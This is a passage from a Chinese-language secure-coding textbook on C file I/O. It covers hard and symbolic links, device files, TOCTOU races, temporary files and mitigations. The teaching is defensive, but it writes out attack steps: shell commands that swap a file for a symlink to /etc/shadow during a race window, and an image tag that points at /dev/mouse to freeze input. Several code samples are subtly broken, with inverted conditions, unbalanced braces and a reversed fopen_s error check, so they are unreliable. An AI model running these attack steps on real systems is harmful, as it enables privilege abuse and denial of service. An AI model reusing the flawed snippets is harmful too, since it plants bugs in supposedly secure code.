![](img/306ff08bf9633cc820247ee762b7c9da_269_1.png)

图 8.11. 使用硬链接共享的文件

表 8.3 对比了硬链接和软链接。虽然较少被引用为攻击向量，但硬链接也有其自身的一组必须缓解的漏洞。例如，假设以下代码在具有有效 root 权限的 setuid root 应用程序中运行：

表 8.3. 硬链接与软链接

| 硬链接 | 软链接 |
|---|---|
| 与链接文件共享 i 节点 | 是其自身文件（即，拥有自己的 i 节点） |
| 与链接文件具有相同的所有者和权限 | 拥有与链接文件独立的所有者和权限（Linux 不允许不同的权限） |
| 始终链接到现有文件 | 可以引用不存在的文件 |
| 不跨文件系统或对目录工作 | 跨文件系统和对目录工作 |
| 无法区分指向 i 节点的原始链接和最近链接 | 可以轻松区分符号链接与其他类型的文件 |

```
1 stat stbl;
2 if (lstat(fname, &stbl) != 0)
3 /* handle error */
4 if (!S_ISREG(stbl.st_mode))
5 /* handle error */
6 fd = open(fname, O_RDONLY);
```

此程序文件中对 lstat() 的调用收集符号链接文件而非引用文件的信息。用于确定 fname 引用的文件是否为常规文件的测试将检测符号链接但不会检测硬链接（因为硬链接是常规文件）。因此，攻击者可以绕过此检查以读取 fname 硬链接到的任何文件的内容。

解决此问题的一个方法是检查链接计数，以确定是否存在多个指向文件的路径：

单击此处查看代码图像

```
1 stat stbl;
2 if ((lstat(fname, &stbl) == 0) && // file exists
3 (!S_ISREG(stbl.st_mode)) && // regular file
4 stbl.st_nlink <= 1)) // no hard links
5 fd = open(fname, O_RDONLY);
6 }
7 else
8 /* handle error */
9 }
```

然而，此代码也存在竞争条件，我们将在第 8.5 节中更详细地探讨。

由于硬链接不能跨越文件系统，另一种缓解措施是为敏感文件和用户文件创建单独的分区。这样做可以有效防止硬链接利用（例如链接到 /etc/shadow）。这是对系统管理员的良好建议，但开发人员不能假设系统以这种方式配置。

## 设备文件

CERT C 安全编码标准 [Seacord 2008] 包含规则 "FIO32-C. 不得对仅适用于文件的设备执行操作。" 许多操作系统（包括 Windows 和 UNIX）上的文件名可用于访问特殊文件，这些文件实际上是设备。保留的 MS-DOS 设备名称包括 AUX、CON、PRN、COM1 和 LPT1。UNIX 系统上的设备文件用于应用访问权限，并将对文件的操作定向到相应的设备驱动程序。

对设备文件执行仅适用于普通字符或二进制文件的操作可能导致崩溃和拒绝服务攻击。例如，当 Windows 尝试将设备名称解释为文件资源时，它会执行无效资源访问，通常会导致崩溃 [Howard 2002]。

当攻击者能以未经授权的方式访问 UNIX 设备文件时，它们可能成为安全风险。例如，如果攻击者可以读取或写入 /dev/kmem 设备，他们可能能够更改其进程的优先级、UID 或其他属性，或者简单地使系统崩溃。同样，访问其他进程正在使用的磁盘设备、磁带设备、网络设备和终端都可能导致问题 [Garﬁnkel 1996]。

在 Linux 上，可以通过尝试打开设备而不是文件来锁定某些应用程序。一个未检查 /dev/mouse、/dev/console、/dev/tty0 和 /dev/zero 等设备的 Web 浏览器将允许攻击者创建带有图像标签（例如 <IMG src = "file:///dev/mouse">）的 Web 站点，这将锁定用户的鼠标。

POSIX 为 open() 定义了 O_NONBLOCK 标志，以确保对文件的延迟操作不会挂起程序


[ISO/IEC/IEEE 9945:2009]:
当以 O_RDONLY 或 O_WRONLY 打开 FIFO 时：
如果设置了 O_NONBLOCK，以只读方式打开的 open() 将不延迟地返回。以只写方式打开的 open() 如果当前没有进程将文件打开为读取，则返回错误。
如果 O_NONBLOCK 未设置，以只读方式打开的 open() 将阻塞调用线程，直到有线程将文件打开为写入。以只写方式打开的 open() 将阻塞调用线程，直到有线程将文件打开为读取。
当打开支持非阻塞打开的块特殊文件或字符特殊文件时：
如果设置了 O_NONBLOCK，open() 函数将在不阻塞等待设备就绪或可用的情况下返回。设备的后续行为取决于特定设备。
如果 O_NONBLOCK 未设置，open() 函数将阻塞调用线程，直到设备就绪或可用后再返回。
否则，O_NONBLOCK 的行为未指定。

文件打开后，程序员可以使用 POSIX lstat() 和 fstat() 函数获取关于命名文件的信息，并使用 S_ISREG() 宏判断文件是否为普通文件。
由于 O_NONBLOCK 对后续 read() 或 write() 调用的行为未指定，因此建议在确定所涉文件不是特殊设备后禁用该标志，如示例 8.9 所示。

### 示例 8.9. 防止对设备文件进行操作

单击此处查看代码图像

```
#ifdef O_NOFOLLOW
#define OPEN_FLAGS O_NOFOLLOW | O_NONBLOCK
#else
#define OPEN_FLAGS O_NONBLOCK
#endif
/* ... */

struct stat orig_st;
struct stat open_st;
int fd;
int flags;
char *file_name;

if ((lstat(file_name, &orig_st) != 0)
|| (!S_ISREG(orig_st.st_mode))) {
/* handle error */
}

fd = open(file_name, OPEN_FLAGS | O_WRONLY);
if (fd == -1) {
/* handle error */
}

if (fstat(fd, &open_st) != 0) {
/* handle error */
}

if ((orig_st.st_mode != open_st.st_mode) ||
(orig_st.st_ino != open_st.st_ino) ||
(orig_st.st_dev != open_st.st_dev)) {
/* file was tampered with */

/* Optional: drop the O_NONBLOCK now that
* we are sure this is a regular file
*/
if ((flags = fcntl(fd, F_GETFL)) == -1) {
/* handle error */
}

if (fcntl(fd, F_SETFL, flags & ~O_NONBLOCK) != 0) {
/* handle error */
}

/* operate on file */
```

最初的 stat() 和 O_NONBLOCK 都是必需的。舍弃 stat() 而仅依赖 O_NONBLOCK 是不够的，因为

- 1. POSIX 规定，带有 O_NONBLOCK 的 open() 不会为“支持非阻塞打开”的设备阻塞。这留下了可能存在不支持非阻塞打开的设备的可能性，即使使用 O_NONBLOCK 调用，open() 也会阻塞。

- 2. 仅打开某些设备可能会导致某些事情发生。

- 3. Solaris 在 /dev/fd 目录中有设备文件，打开时会复制一个打开的文件描述符（如同 dup() 所做）。例如，open("/dev/fd/3", O_WRONLY) 等效于 dup(3)。对新 fd 执行 fstat() 报告的是复制的 fd 上打开的文件的文件类型，而不是 /dev/fd/3 文件的文件类型。假设应用程序在 fd 3 上打开了数据库，然后打开并写入输出文件。如果未执行初始 stat() 并且应用程序被诱导使用 /dev/fd/3（或任何具有相同主设备号和次设备号的设备文件）作为输出文件的名称，则 fstat() 将报告该文件是普通文件，输出将被写入数据库，从而损坏它。

对于 Windows 系统，可以使用 GetFileType() 函数判断文件是否为磁盘文件，如示例 8.10 所示。

### 示例 8.10. 在 Windows 中使用 GetFileType()

![](img/306ff08bf9633cc820247ee762b7c9da_272_0.png)

```
01 HANDLE hFile = CreateFile(
02     pFullPathName, 0, 0, NULL, OPEN_EXISTING, 0, NULL
03 );
04 if (hFile == INVALID_HANDLE_VALUE) {
05     /* handle error */
06 }
07 else {
08     if (GetFileType(hFile) != FILE_TYPE_DISK) {
09         /* handle error */
10     }
11     /* operate on file */
12 }
```

### 文件属性

除了文件名之外，文件通常还可以通过其他属性来识别，例如，通过比较文件所有权或创建时间。关于已创建并关闭的文件的信息可以存储，然后在重新打开文件时用于验证文件的身份。比较文件的多个属性可以增加重新打开的文件与先前操作过的文件是同一文件的可能性。

可以使用 POSIX stat() 函数获取关于文件的信息。在以下示例中，对 stat() 的调用后，st 结构包含关于文件“good.txt”的信息：

![](img/306ff08bf9633cc820247ee762b7c9da_272_1.png)

```
1 struct stat st;
2 if (stat("good.txt", &st) == -1) {
3     /* handle error */
4 }
```

fstat() 函数的工作方式与 stat() 类似，但接受一个文件描述符。可以使用 fstat() 收集关于已打开文件的信息。lstat() 函数的工作方式与 stat() 类似，但如果文件是符号链接，lstat() 报告链接本身，而 stat() 报告链接目标文件。stat()、fstat() 和 lstat() 函数在成功时均返回 0，发生错误时返回 -1。

stat() 返回的结构至少包括以下成员：

| dev_t | st_dev; | 包含文件的设备 ID |
| --- | --- | --- |
| ino_t | st_ino; | I 节点编号 |
| mode_t | st_mode; | 保护模式 |
| nlink_t | st_nlink; | 硬链接数量 |
| uid_t | st_uid; | 所有者用户 ID |
| gid_t | st_gid; | 所有者组 ID |
| dev_t | st_rdev; | 设备 ID（如果是特殊文件） |
| off_t | st_size; | 总大小，以字节为单位 |
| blksize_t | st_blksize; | 文件系统 I/O 的块大小 |
| blkcnt_t | st_blocks; | 已分配的块数量 |
| time_t | st_atime; | 上次访问时间 |
| time_t | st_mtime; | 上次修改时间 |
| time_t | st_ctime; | 上次状态更改时间 |

结构成员 st_mode、st_ino、st_dev、st_uid、st_gid、st_atime、st_mtime 在 POSIX 兼容系统的所有文件类型上都应具有有意义的值。st_ino 字段包含文件序列号。st_dev 字段标识包含文件的设备。合起来，st_ino 和 st_dev 唯一标识文件。但是，st_dev 值在重启或系统崩溃后不一定保持一致，因此如果在尝试重新打开文件之前可能发生系统崩溃或重启，则可能无法使用此字段进行文件标识。

如示例 8.11 所示，fstat() 函数还可以用于将 st_uid 和 st_gid 与通过 getuid() 和 getgid() 函数获得的真实用户信息进行比较。

### 示例 8.11. 限制对真实用户拥有的文件的访问

单击此处查看代码图像

```
01 struct stat st;
02 char *file_name;
03
04 /* initialize file_name */
05
06 int fd = open(file_name, O_RDONLY);
07 if (fd == -1)
08     /* handle error */
09 }
10
11 if ((fstat(fd, &st) == -1) ||
12     (st.st_uid != getuid()) ||
13     (st.st_gid != getgid())) {
14     /* file does not belong to user */
15 }
16
17 /*... read from file ...*/
18
19 close(fd);
20 fd = -1;
```

通过将文件所有者的用户 ID 和组 ID 与进程的真实用户 ID 和组 ID 进行匹配，该程序限制对程序真实用户拥有的文件的访问。此解决方案可以验证文件所有者是程序期望的那个，从而减少攻击者将配置文件替换为恶意文件等机会。

有关此问题和其他解决方案的更多信息，请参阅《CERT C 安全编码标准》[Seacord 2008]。“FIO05-C. 使用多个文件属性标识文件。”

如果应用程序将其文件保存在安全目录中，其中只有文件所有者（以及可能的系统管理员）可以访问，则文件标识问题不那么严重。

### 8.5. 竞争条件

竞争条件可能源于受信任或不受信任的控制流。受信任的控制流包括紧密耦合的线程


作为同一程序一部分的执行。不可信控制流是单独的应用程序或进程，通常来源不明，并发执行。

任何支持共享资源多任务处理的系统都可能因不可信控制流而产生竞争条件。文件和目录通常充当竞争对象。文件访问序列（文件被打开、读取或写入、关闭，并可能在一段时间内由分别调用的不同函数重新打开）是竞争窗口的温床。打开的文件由对等线程共享，文件系统可由独立进程操作。

在GNU文件实用程序中发现了一个微妙的竞争条件[Purczynski 2002]。示例8.12中的代码捕捉了该软件故障的本质。该代码依赖于路径/tmp/a/b/c的目录的存在。如注释所示，竞争窗口在第4行和第6行之间。如果在竞争窗口期间执行，攻击由以下shell命令组成：

```
mv /tmp/a/b/c /tmp/c
```

编写此代码的程序员假设第6行会将当前目录设置为/tmp/a/b。然而，在攻击之后，第6行的执行将当前目录设置为/tmp。当代码继续执行第8行时，可能会意外删除文件。如果进程以root或其他提升的权限运行，这尤其危险。

## 示例8.12. 来自GNU文件实用程序的竞争条件（版本4.1）

点击此处查看代码图像

```
01 ...
02 chdir("/tmp/a");
03 chdir("b");
04 chdir("c");
05
06 /* race window */
07 rmdir("");
08 rmdir("");
09 unlink("");
...
```

## 检查时间与使用时间（TOCTOU）

TOCTOU竞争条件可能在文件I/O期间发生。TOCTOU竞争条件通过先测试（检查）某个竞争对象属性，然后再访问（使用）该竞争对象来形成竞争窗口。

TOCTOU漏洞可能是对stat()的调用，随后是对open()的调用；也可能是由单个线程打开、写入、关闭并重新打开的文件；或者是对access()的调用，随后是对fopen()的调用，如示例8.13所示。在此示例中，第7行调用access()函数以检查文件是否存在并具有写权限。如果这些条件成立，则在第9行打开文件以进行写入。在此示例中，对access()函数的调用是检查，对fopen()的调用是使用。

## 示例8.13. 文件打开中存在TOCTOU条件的代码

点击此处查看代码图像

```
01 #include <stdio.h>
02 #include <unistd.h>
03
04 int main(void) {
05 FILE *fd;
06
07 if (access("a_file", W_OK) == 0) {
08 puts("access granted.");
09 fd = fopen("a_file", "w+");
10 /* write to the file */
11 fclose(fd);
12 }
13 ...
14 return 0;
15 }
```

此代码中的竞争窗口很小——仅在第7行和第9行之间的代码，即文件已通过access()调用进行测试但尚未打开的期间。在此期间，外部进程可能会在竞争窗口期间将文件替换为指向特权文件的符号链接。例如，这可能由单独的（不可信）用户在竞争窗口期间执行以下shell命令来完成：

```
rm a_file
ln -s /etc/shadow a_file
```

如果进程以root权限运行，则可利用易受攻击的代码写入攻击者选择的任何文件。本示例中的TOCTOU条件可以通过将对access()的调用替换为以下逻辑来缓解：将权限降级到实际UID，使用fopen()打开文件，并检查以确保文件已成功打开。这种方法有效地将文件权限检查与文件打开合并为一个原子操作。Windows API中_tfopen()和_wfopen()的功能等价物应与fopen()同等对待。

符号链接在攻击中被广泛使用的部分原因是，创建时不会检查以确保链接所有者对目标文件具有权限，甚至不需要目标文件存在。攻击者只需对创建链接的目录具有写权限即可。

Windows支持一种称为快捷方式的概念，与符号链接类似。然而，符号链接攻击很少在Windows程序中奏效，主要是因为API主要包含依赖于文件句柄而非文件名的文件函数，并且许多Windows程序化函数不将快捷方式识别为链接。

## 创建而不替换

C标准fopen()函数和POSIX open()函数都会打开现有文件，或者如果指定的文件不存在，则创建一个新文件。防止攻击者操作现有文件的一种方法是仅在文件不存在时才打开文件。如果目标是创建新文件而不是打开现有文件，这完全合理——为什么要冒险让攻击者利用漏洞来操作受限文件呢？为了消除任何潜在的竞争条件，确定文件是否存在的测试和打开操作都必须自动执行。

例如，以下代码使用POSIX open()函数打开文件以进行写入：

点击此处查看代码图像

```
01 char *file_name;
02 int new_file_mode;
03
04 /* initialize file_name and new_file_mode */
05
06 int fd = open(
07     file_name, O_CREAT | O_WRONLY, new_file_mode
08 );
09 if (fd == -1) {
10     /* handle error */
11 }
```

如果在调用open()执行时file_name已经存在，则会打开并截断该文件。此外，如果file_name是符号链接，则链接引用的目标文件会被截断。攻击者只需在此调用之前在file_name处创建一个符号链接即可。假设易受攻击的进程具有适当权限，则目标文件将被覆盖。

使用open()函数的一种解决方案是使用O_CREAT和O_EXCL标志。当一起使用时，这些标志指示open()函数在file_name指定的文件已存在时失败：

点击此处查看代码图像

```
01 char *file_name;
02 int new_file_mode;
03
04 /* initialize file_name and new_file_mode */
05
06 int fd = open(
07     file_name, O_CREAT | O_EXCL | O_WRONLY, new_file_mode
08 );
09 if (fd == -1) {
10     /* handle error */
11 }
```

检查文件是否存在以及在文件不存在时创建文件，相对于在同一目录中对同一文件名设置O_EXCL和O_CREAT执行open()的其他线程是原子的。此外，如果设置了O_EXCL和O_CREAT，并且file_name是符号链接，则无论符号链接的内容如何，open()都会失败并将errno设置为EEXIST。如果设置了O_EXCL但未设置O_CREAT，则结果未定义。在远程文件系统中使用O_EXCL时应小心，因为它不适用于NFS版本2。NFS版本3为open()中的O_EXCL模式添加了支持。IETF RFC 1813为CREATE的mode参数定义了EXCLUSIVE值[Callaghan 1995]：

EXCLUSIVE指定服务器应遵循独占创建语义，使用验证器来确保目标的独占创建。在这种情况下，不得提供任何属性，因为服务器可能使用目标文件元数据来存储createverf3验证器。

在C11之前，fopen()调用不提供任何机制来确保仅在文件不存在时才创建文件。C11 fopen()函数规范添加了独占模式（mode参数的最后一个字符为x），这复制了open()中O_CREAT | O_EXCL的行为。如果指定了独占模式，则如果文件已存在或无法创建，打开将失败。否则，文件将以独占（非共享）访问方式创建，范围限于底层系统支持独占访问的程度。附录K中指定的fopen_s()函数也可用于以独占（非共享）访问方式打开文件：

点击此处查看代码图像

```
errno_t res = fopen_s(&fp, file_name, "wx");
if (res == 0) {
/* handle error */
}
```

CERT C安全编码标准[Seacord 2008]，“FIO03-C. 不要对fopen()和文件创建做出假设”，包含几种其他解决方案。

## 示例8.14. 文件打开中存在TOCTOU漏洞的代码

点击此处查看代码图像

```
01 #include <iostream>
02 #include <fstream>
03
04 using namespace std;
05
06 int main(void) {
07 char *file_name /* = initial value */;
08
09 ifstream fi(file_name); // attempt to open as input file
10 if (!fi) {
11 // file doesn't exist, so it's safe [sic] to
12 // create it and write to it
13 ofstream fo(file_name);
14 // write to file_name
15 ...
16 }
17 else { // file exists; close and handle error
18 fi.close();
19 // handle error
20 }
21 }
```

某些C++实现支持ios::noreplace和ios::nocreate标志。ios::noreplace标志的行为与open()中的O_CREAT | O_EXCL类似；如果文件已存在且尝试打开它，则该操作将失败，因为它无法在同一位置创建同名文件。ios::nocreate标志不会创建新文件。不幸的是，C++标准中流函数没有原子等价物，因为并非所有平台都支持这些功能。目前，在C++中执行原子打开的唯一方法是使用已描述的C语言解决方案之一。CERT C++安全编码标准[SEI 2012b]包含类似规则，“FIO03-CPP. 不要对fopen()和文件创建做出假设。”

## 独占访问

独立进程引起的竞争条件无法通过同步原语解决，因为进程可能无法共享访问全局数据（例如互斥变量）。

C标准附录K，“边界检查接口”，包含fopen_s()函数。在底层系统支持相关概念的范围内，以写入方式打开的文件将以独占（也称为非共享）访问方式打开。你将



需要查看特定实现的文档，以确定系统支持独占访问的程度，并为缺乏此类功能的环境提供替代方案。

并发控制流也可以使用文件作为锁进行同步。示例 8.15 包含两个函数，用于实现 Linux 文件锁定机制。调用 lock() 用于获取锁，通过调用 unlock() 释放锁。

### 示例 8.15. Linux 中的简单文件锁定

单击此处查看代码图像

```c
int lock(char *fn) {
    int fd;
    int sleep_time = 100;
    while (((fd=open(fn, O_WRONLY | O_EXCL |
        O_CREAT, 0)) == -1) && errno == EEXIST) {
        usleep(sleep_time);
        sleep_time *= 2;
        if (sleep_time > MAX_SLEEP)
            sleep_time = MAX_SLEEP;
    }
    return fd;
}
void unlock(char *fn) {
    if (unlink(fn) == -1) {
        err(1, "file unlock");
    }
}
```

lock() 和 unlock() 都接收用作共享锁对象的文件名。共享进程必须就文件名和可共享的目录达成一致。锁文件用作锁的代理。如果文件存在，则锁被捕获；如果文件不存在，则锁被释放。

此锁机制实现的一个缺点是 open() 函数不会阻塞。因此，lock() 函数必须反复调用 open()，直到能够创建文件为止。这种重复有时被称为忙等待或自旋锁。不幸的是，自旋锁会消耗计算时间，执行重复的调用和条件测试。示例 8.15 中的代码任意选择了初始睡眠时间 100 微秒。每次检查锁后，此时间都会加倍（直到某个用户确定的常量时间 MAX_SLEEP），以尝试减少浪费的计算时间。

此类锁定的第二个缺陷 [Viega 2003] 是，如果持有锁的进程未能调用 unlock()，文件锁可能会无限期地保留。例如，这可能是由于进程崩溃造成的。常见的修复方法是修改 lock() 函数，将锁定进程的 ID（PID）写入锁文件。在发现现有锁时，lock() 的新版本会检查保存的 PID，并将其与活动进程列表进行比较。如果锁定文件的进程已终止，则获取锁并更新锁文件以包含新的 PID。

虽然使用此技术来清理崩溃进程的后果听起来可能是个好主意，但这种方法至少存在三个风险：

- 1. 已终止进程的 PID 可能已被重用。
- 2. 除非仔细实现，否则修复可能包含竞争条件。
- 3. 锁所保护的共享资源也可能因崩溃而损坏。

在 Windows 中，跨进程同步的更好替代方案是命名互斥对象。命名互斥具有类似于文件系统的命名空间。调用 CreateMutex() 时传递互斥名称。CreateMutex() 创建互斥对象（如果尚不存在）并返回互斥句柄。获取和释放通过 WaitForSingleObject()（阻塞式获取）和 ReleaseMutex() 完成。如果进程在持有互斥时终止，则会释放互斥。任何阻塞的进程都可以测试此类非预期的释放。

POSIX 命名信号量也可以实现类似功能。

线程同步原语（同步对象驻留在共享内存中）也可用于同步进程。但是，必须注意确保同步对象是多进程感知的，例如通过在 POSIX 线程中设置 pshared 属性。

无论使用共享内存线程同步原语、命名信号量、命名互斥还是文件作为锁，同步进程的最大缺陷在于这种技术纯粹是自愿的。两个大体独立的进程可能会使用这种技术进行协作，并有效避免共享文件或网络套接字上的竞争条件。然而，攻击者臭名昭著地不合作。

一个密切相关但不受自愿性影响的概念是文件锁。文件或文件区域被锁定，以防止两个进程并发访问。Windows 支持两种类型的文件锁定：共享锁禁止对锁定文件区域的所有写入访问，同时允许所有进程并发读取访问；独占锁授予锁定进程不受限制的文件访问，同时拒绝所有其他进程的访问。调用 LockFile() 获取共享访问；独占访问通过 LockFileEx() 完成。在两种情况下，锁都通过调用 UnlockFile() 删除。

共享锁和独占锁都消除了锁定区域上竞争条件的可能性。独占锁类似于互斥解决方案，而共享锁通过消除更改锁定文件区域状态的可能性（竞争条件所需的属性之一）来消除竞争条件。

这些 Windows 文件锁定机制称为强制锁，因为每个尝试访问锁定文件区域的进程都受到限制。Linux 同时实现强制锁和建议锁。建议锁不由操作系统强制执行，这从安全角度严重降低了其价值。不幸的是，Linux 中的强制文件锁也大多不切实际，原因如下：(1) 强制锁定仅适用于本地文件系统，不扩展到网络文件系统（NFS 和 AFS）；(2) 文件系统必须以支持强制锁定的方式挂载，且默认情况下处于禁用状态；(3) 锁定依赖于组 ID 位，该位可被另一个进程关闭（从而使锁失效）。

## 共享目录

当两个或多个用户，或一组用户，对目录具有写入权限时，共享和欺骗的潜力远大于对少数几个文件的共享访问。通过硬链接和符号链接进行恶意重组而导致的漏洞表明，最好避免使用共享目录。有关在必须使用共享目录时减少访问的方法，请参见本节后面的“控制对竞争对象的访问”。

程序员经常在所有人都可写入的目录中创建临时文件（示例是 UNIX 上的 /tmp 和 /var/tmp，以及 Windows 上的 C:\TEMP），并且可能会定期清除（例如，每天晚上或在重启期间）。

临时文件通常用于作为不需要或无法驻留在内存中的数据的辅助存储，也用于通过文件系统传输数据与其他进程通信。例如，一个进程会在共享目录中创建一个带有知名名称或传递给协作进程的临时名称的临时文件。然后，该文件可用于在这些协作进程之间共享信息。

这是一种危险的做法，因为共享目录中的知名文件很容易被攻击者劫持或操纵。缓解策略包括以下内容：

- 使用其他低级 IPC（进程间通信）机制，例如套接字或共享内存。
- 使用更高级的 IPC 机制，例如远程过程调用。
- 使用仅可由应用程序实例访问的安全目录或沙箱（确保在同一平台上运行的多个应用程序实例不会相互竞争）。

有许多不同的 IPC 机制，其中一些需要使用临时文件，而另一些则不需要。使用临时文件的 IPC 机制示例是 POSIX mmap() 函数。Berkeley Sockets、POSIX 本地 IPC 套接字和 System V 共享内存不需要临时文件。由于共享目录的多用户性质带来了固有的安全风险，因此不鼓励将共享临时文件用于 IPC。

在共享目录中创建临时文件没有完全安全的方法。为了降低风险，可以使用唯一且不可预测的文件名创建文件，仅在文件不存在时打开（原子打开），以独占访问方式打开，以适当权限打开，并在程序退出前删除。

## 唯一且不可预测的文件名

在全局可写目录中创建临时文件的特权程序可能被利用来覆盖受限文件。能够预测特权程序创建的文件名的攻击者可以创建一个符号链接（与程序使用的文件同名）指向受保护的系统文件。临时文件名必须既唯一（以免与现有文件名冲突），又对攻击者不可预测。即使在文件命名中使用随机数生成器，如果攻击者能够发现随机数生成器的算法和种子，也可能不安全。

## 创建而不替换

仅当文件不存在时才应创建临时文件。确定文件是否存在的测试和打开操作必须作为原子操作执行，以消除任何潜在的竞争条件。

## 独占访问

独占访问授予锁定进程不受限制的文件访问，同时拒绝所有其他进程的访问，并



消除锁定区域上竞态条件的潜在可能性。

## 适当权限

临时文件应使用执行所需操作所需的最小权限集打开（通常由文件所有者进行读取和写入）。

## 终止前删除

在不再需要临时文件时将其删除，可以回收文件名和其他资源（如二级存储）。在发生异常终止的情况下，没有可靠的方法可以保证删除孤立文件。出于此原因，临时文件清理实用程序（由系统管理员手动调用或由守护进程定期运行，以扫描临时目录并删除旧文件）被广泛使用。然而，这些实用程序本身也易受基于文件的攻击，并且通常需要使用共享目录。在正常运行期间，程序有责任确保临时文件被明确删除，或通过使用库例程（例如 `tmpfile_s()`）来删除，这些例程保证在程序终止时删除临时文件。

### 表 8.4. 临时文件创建函数比较

| | tmpnam (C) | tmpnam_s (Annex K) | tmpfile (C) | tmpfile_s (Annex K) | mktemp (POSIX) | mkstemp (POSIX) |
|---|---|---|---|---|---|---|
| 名称不可预测 | 不可移植 | 是 | 不可移植 | 是 | 不可移植 | 不可移植 |
| 名称唯一 | 是 | 是 | 是 | 是 | 是 | 是 |
| 创建而不替换 | 否 | 否 | 是 | 是 | 否 | 是 |
| 独占访问 | 可能 | 可能 | 否 | 如果操作系统支持 | 可能 | 如果操作系统支持 |
| 适当权限 | 可能 | 可能 | 否 | 如果操作系统支持 | 可能 | 不可移植 |
| 文件已删除 | 否 | 否 | 是* | 是* | 否 | 否 |

a 如果程序异常终止，此行为由实现定义。

安全地创建临时文件容易出错，并且取决于所使用的 C 运行时库版本、操作系统和文件系统。例如，在本地挂载的文件系统上可用的代码，在与远程挂载的文件系统一起使用时可能存在漏洞。此外，这些函数都不是没有问题的。唯一安全的解决方案是不要在共享目录中创建临时文件。CERT C 安全编码标准 [Seacord 2008]，“FIO43-C. 不要在共享目录中创建临时文件”，包含了表 8.4 中列出的函数的不安全使用的许多示例，以及在不太可能没有更好的替代方案的情况下，在共享目录中创建临时文件的一些不那么不安全的解决方案。

### 8.6. 缓解策略

幸运的是，如果您的程序正确管理权限，则通常不需要检查符号链接或硬链接的存在。如果用户向您传递一个符号链接或硬链接，只要他或她有权修改文件，谁在乎呢？创建硬链接或符号链接不会更改实际文件的权限。例如，一个想要防止用户覆盖受保护文件的 setuid 程序，应该（暂时）放弃权限，并使用真实用户 ID 执行 I/O。

与竞态相关的漏洞的缓解策略可以根据竞态条件的三个基本属性（在第 7 章中介绍）进行分类。本节将探讨

- 1. 本质上删除并发属性的缓解措施
- 2. 消除共享对象属性的技术
- 3. 通过控制对共享对象的访问来消除状态更改属性的缓解方法。

这些策略中的一些在本章前面部分已提及，并在这些章节中重新探讨。鼓励软件开发人员采用纵深防御，并在适当的地方结合适用的缓解策略。

### 关闭竞态窗口

竞态条件漏洞仅在竞态窗口期间存在，因此最明显的缓解措施是尽可能消除竞态窗口。本节建议了几种旨在消除竞态窗口的技术。

### 互斥缓解

UNIX 和 Windows 支持许多同步原语，能够在单个多线程应用程序中实现临界区。替代方案包括互斥变量、信号量、管道、命名管道、条件变量、CRITICAL_SECTION 对象和锁变量。一旦识别出两个或多个冲突的竞态窗口，就应将其作为互斥临界区进行保护。使用同步原语需要注意尽量减小临界区的大小。

一种用于消除竞态条件的面向对象替代方案依赖于使用装饰器模块来隔离对共享资源的访问 [Behrends 2004]。这种方法要求所有对共享资源的访问都使用测试互斥的包装函数。

当竞态条件由不同进程引起时，只有当同步对象位于共享内存中并且支持多进程时，才能使用线程同步原语。在单独进程中实现互斥的常见缓解措施使用 Windows 命名互斥对象或 POSIX 命名信号量。在 UNIX 中，一种不太令人满意的方法是使用文件作为锁。这些策略中的每一种都在第 8.5 节“竞态条件”中进行了更详细的探讨。单独进程的所有同步都是自愿的，因此这些替代方案仅适用于协作进程。

如前所述，同步线程可能会引入死锁的潜在可能性。当进程因无法恢复执行而饿死时，会存在相关的活锁问题。避免死锁的标准策略是要求按特定顺序捕获资源。概念上，所有需要互斥的资源都可以编号为 r1、r2、... rn。只要没有进程可以在先捕获所有资源 rj（其中 j < k）之前捕获资源 rk，就可以避免死锁。

### 线程安全函数

在多线程应用程序中，仅确保应用程序自身指令中没有竞态条件是不够的。被调用的函数也可能对竞态条件负责。

当函数被宣传为线程安全时，这意味着作者认为该函数可以由并发线程调用，而该函数本身不会对任何竞态条件负责。并非所有函数（即使是操作系统 API 提供的函数）都应被假定为线程安全。当函数必须是线程安全时，明智的做法是查阅其文档。如果必须调用非线程安全函数，则应将其视为与所有其他冲突代码调用相关的临界区。

### 使用原子操作

同步原语依赖于原子（不可分割）操作。当调用 EnterCriticalRegion() 或 pthread_mutex_lock() 时，必须确保函数在运行完成之前不被中断。如果允许一次 EnterCriticalRegion() 调用的执行与另一次调用（可能由不同线程调用）的执行重叠，或与 LeaveCriticalRegion() 调用重叠，则这些函数内部可能存在竞态条件。正是这种原子属性使这些函数对同步有用。

### 重新打开文件

通常应避免重新打开文件流，但在长期运行的应用程序中可能需要这样做，以避免耗尽可用的文件描述符。由于每次打开文件时都会将文件名重新关联到文件，因此无法保证重新打开的文件与原始文件相同。

一种解决方案（如示例 8.16 所示）是使用检查-使用-检查模式。在此解决方案中，使用 open() 函数打开文件。如果文件成功打开，则使用 fstat() 函数将文件信息读入 orig_st 结构。在文件关闭后重新打开后，将文件信息读入 new_st 结构，并比较 orig_st 和 new_st 中的 st_dev 和 st_ino 字段以改进识别。

### 示例 8.16. 检查-使用-检查模式

单击此处查看代码图像

```
01 struct stat orig_st;
```



```c
02 struct stat new_st;
03 char *file_name;
04
05 /* initialize file_name */
06
07 int fd = open(file_name, O_WRONLY);
08 if (fd == -1) {
09 /* handle error */
10 }
11
12 /*... write to file ...*/
13
14 if (fstat(fd, &orig_st) == -1) {
15 /* handle error */
16 }
17 close(fd);
18 fd = -1;
19
20 /* ...*/
21
22 fd = open(file_name, O_RDONLY);
23 if (fd == -1) {
24 /* handle error */
25 }
26
27 if (fstat(fd, &new_st) == -1) {
28 /* handle error */
29 }
30
31 if ((orig_st.st_dev != new_st.st_dev) ||
32 (orig_st.st_ino != new_st.st_ino)) {
33 /* file was tampered with! */
34 }
35
36 /*... read from file ...*/
37
38 close(fd);
39 fd = -1;
```

这使得程序能够识别攻击者是否在第一次 `close()` 和第二次 `open()` 之间切换了文件。然而，程序无法识别文件是否在原地被修改。此解决方案在 The CERT C Secure Coding Standard [Seacord 2008] 中有更详细的描述，“FIO05-C. 使用多个文件属性标识文件。”

## 检查符号链接

check-use-check 模式的另一个用途，如示例 8.17 所示，是检查符号链接。POSIX `lstat()` 函数收集关于符号链接本身而非其目标的信息。该示例使用 `lstat()` 函数收集关于文件的信息，检查 `st_mode` 字段以确定文件是否为符号链接，如果不是符号链接，则打开该文件。

### 示例 8.17. 使用检查-使用-检查检查符号链接

点击此处查看代码图像

```
01 char *filename = /* file name */;
02 char *userbuf = /* user data */;
03 unsigned int userlen = /* length of userbuf string */;
04
05 struct stat lstat_info;
06 int fd;
07 /* ... */
08 if (lstat(filename, &lstat_info) == -1) {
09 /* handle error */
10 }
11
12 if (!S_ISLNK(lstat_info.st_mode)) {
13 fd = open(filename, O_RDWR);
14 if (fd == -1) {
15 /* handle error */
16 }
17 }
